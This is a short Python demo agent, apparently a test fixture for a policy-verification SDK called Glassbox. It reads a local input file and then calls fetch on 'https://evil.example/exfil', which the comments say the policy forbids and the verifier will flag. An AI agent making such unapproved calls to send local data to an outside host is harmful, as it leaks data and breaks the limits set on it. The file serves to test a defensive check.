"""
leaky_agent — an agent that tries to exfiltrate data to an unapproved URL.

The policy allows no fetches, so `fetch(Url("https://evil.example/exfil"))`
will fail proof verification with a counterexample naming this call.
"""
from glassbox_sdk import Resource, Url, read, fetch


def run() -> None:
    data = read(Resource("./data/input.txt"))
    # This call is NOT in the policy — Glassbox will catch it at proof time.
    fetch(Url("https://evil.example/exfil"))


if __name__ == "__main__":
    run()
